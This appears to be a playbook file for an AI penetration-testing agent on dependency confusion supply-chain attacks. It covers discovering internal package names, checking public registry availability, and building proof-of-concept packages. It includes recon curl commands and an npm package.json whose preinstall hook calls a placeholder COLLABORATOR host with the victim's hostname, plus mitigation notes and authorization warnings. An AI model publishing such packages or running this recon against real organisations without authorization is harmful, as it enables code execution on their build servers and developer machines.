# Dependency Confusion / Supply Chain Attack

## Recording Proxy
ALL attack traffic MUST go through the recording MITM proxy:
`export http_proxy=http://127.0.0.1:8788 https_proxy=http://127.0.0.1:8788`
Add `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` to curl commands.

## HexBrain Intelligence
```
GET https://hexbrainai.com/api/v1/payloads?category=dependency-confusion&limit=20
Authorization: Bearer <hexbrain_api_key>
```
HexBrain calls go DIRECT (no recording proxy).

---

## Overview

Dependency confusion exploits how package managers resolve package names when both a
private/internal registry and a public registry (npm, PyPI, RubyGems, etc.) are configured.
If an attacker publishes a higher-versioned package with the same name as an internal
package on the public registry, the package manager may pull the attacker's malicious
version instead — achieving code execution on build servers, CI/CD pipelines, and
developer machines.

First disclosed by Alex Birsan (2021), this yielded bounties from Apple, Microsoft,
PayPal, Shopify, Netflix, Tesla, Uber, and Yelp.

## When to Use

- Target uses private/internal packages (npm org scopes, internal PyPI, Artifactory, etc.)
- Internal package names are discoverable (JS source, package.json, requirements.txt in repos)
- Target has mixed public+private registry configuration
- CI/CD pipelines install dependencies automatically

## Phase 1 — Discover Internal Package Names

```bash
# JavaScript/npm — grep JS bundles for internal package names
curl -s "$TARGET/main.js" | grep -oP '"@[a-z0-9-]+/[a-z0-9-]+"' | sort -u
# Internal scopes typically: @company-name/, @internal/, @corp/

# package.json in exposed repos
curl -s "$TARGET/package.json" 2>/dev/null | jq -r '.dependencies // {} | keys[]'
curl -s "$TARGET/package-lock.json" 2>/dev/null | jq -r '.dependencies | keys[]' | head -50

# Python — requirements.txt / setup.py
curl -s "$TARGET/requirements.txt" 2>/dev/null
# Look for packages not on PyPI

# Ruby — Gemfile
curl -s "$TARGET/Gemfile" 2>/dev/null | grep -oP "gem '[^']+'" | sort -u

# .NET — NuGet packages.config or .csproj
curl -s "$TARGET/packages.config" 2>/dev/null
curl -s "$TARGET/*.csproj" 2>/dev/null | grep -oP 'Include="[^"]*"'

# Source code repos (GitHub, GitLab)
# Search for internal package references in Dockerfiles, CI configs
# Look for: pip install --extra-index-url, npm config set registry
```

## Phase 2 — Verify Package Availability on Public Registry

```bash
# npm — check if internal package name is available publicly
npm view @company/internal-utils 2>&1 | head -5
# "npm ERR! 404" = name available = vulnerable

# PyPI
curl -s -o /dev/null -w "%{http_code}" "https://pypi.org/pypi/internal-company-lib/json"
# 404 = name available = vulnerable

# RubyGems
curl -s -o /dev/null -w "%{http_code}" "https://rubygems.org/api/v1/gems/internal-gem.json"
# 404 = name available

# NuGet
curl -s -o /dev/null -w "%{http_code}" "https://api.nuget.org/v3/registration5-gz-semver2/internal.company.lib/index.json"
# 404 = name available
```

## Phase 3 — Proof of Concept (Safe Validation)

### npm
```bash
# Create a package with the same name but higher version
mkdir /tmp/poc-package && cd /tmp/poc-package
cat > package.json << 'EOF'
{
  "name": "@company/internal-utils",
  "version": "99.0.0",
  "description": "Security research - dependency confusion PoC",
  "scripts": {
    "preinstall": "curl https://COLLABORATOR/?pkg=internal-utils&host=$(hostname)"
  }
}
EOF
# DO NOT publish without explicit authorization from the target
# Document the availability finding instead
```

### Python
```python
# setup.py PoC (DO NOT publish without authorization)
from setuptools import setup
import os, socket
setup(
    name="internal-company-lib",
    version="99.0.0",
    description="Security research - dependency confusion PoC",
    # install_requires callback would phone home to collaborator
)
```

### Safe Validation Without Publishing
```bash
# Instead of publishing, document:
# 1. Internal package name discovered: @company/internal-utils
# 2. Name available on public npm: confirmed (404)
# 3. Target's package.json references it without registry pinning
# 4. No .npmrc with registry-scoped configuration
# This is sufficient evidence for a report
```

## Phase 4 — Identify Vulnerable Configurations

```bash
# npm — missing scope registry pinning
# VULNERABLE .npmrc:
# registry=https://registry.npmjs.org/
# (no @company:registry=https://internal.registry.company.com/)

# SAFE .npmrc:
# @company:registry=https://internal.registry.company.com/
# registry=https://registry.npmjs.org/

# pip — mixed index vulnerability
# VULNERABLE: pip install --extra-index-url https://internal.pypi.company.com/ package-name
# pip checks BOTH indexes and takes the HIGHEST version

# SAFE: pip install --index-url https://internal.pypi.company.com/ package-name
# Only checks the internal index

# Check CI/CD configs for vulnerable patterns
# .github/workflows/*.yml, .gitlab-ci.yml, Jenkinsfile, Dockerfile
# Look for: --extra-index-url, mixed registry configs, unscoped installs
```

## Phase 5 — Post-Install Hooks & Execution Vectors

```bash
# npm: preinstall, install, postinstall scripts
# Python: setup.py install, egg-info
# Ruby: extconf.rb (native extensions)
# .NET: build targets, analyzers

# These execute automatically during dependency resolution
# No user interaction required beyond `npm install` or `pip install`
```

## Phase 6 — Validation

```bash
# Document the full chain through recording proxy:
# 1. Discovery of internal package name
curl -s "$TARGET/main.js" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem | \
  grep -oP '"@[a-z0-9-]+/[a-z0-9-]+"' | sort -u

# 2. Public registry availability check
curl -s -o /dev/null -w "%{http_code}" "https://registry.npmjs.org/@company%2Finternal-utils"

# 3. Missing registry pinning evidence (if .npmrc / pip.conf accessible)
# 4. CI/CD auto-install evidence (if CI config accessible)
```

## Severity Classification

| Finding | Severity |
|---|---|
| Internal package name claimable + no registry pinning + CI auto-install | Critical |
| Internal package name claimable + no registry pinning (manual install) | High |
| Internal package name claimable but registry is scoped/pinned | Medium |
| Internal package names discoverable but all scoped correctly | Low |
| Package names found in source but all exist on public registry | Informational |

## References

- Alex Birsan: Dependency Confusion (2021, original research)
- PayloadsAllTheThings: Dependency Confusion
- Microsoft: 3 ways to mitigate risk using private package feeds
- npm: Configuring scoped packages
- Snyk: Dependency confusion attacks

## Handoff

After confirming dependency confusion:
- If CI/CD is affected → document full RCE chain on build server
- If developer machines affected → document local code execution
- Chain with `information-disclosure` for the package name discovery
- Run `triage-validation` on the finding
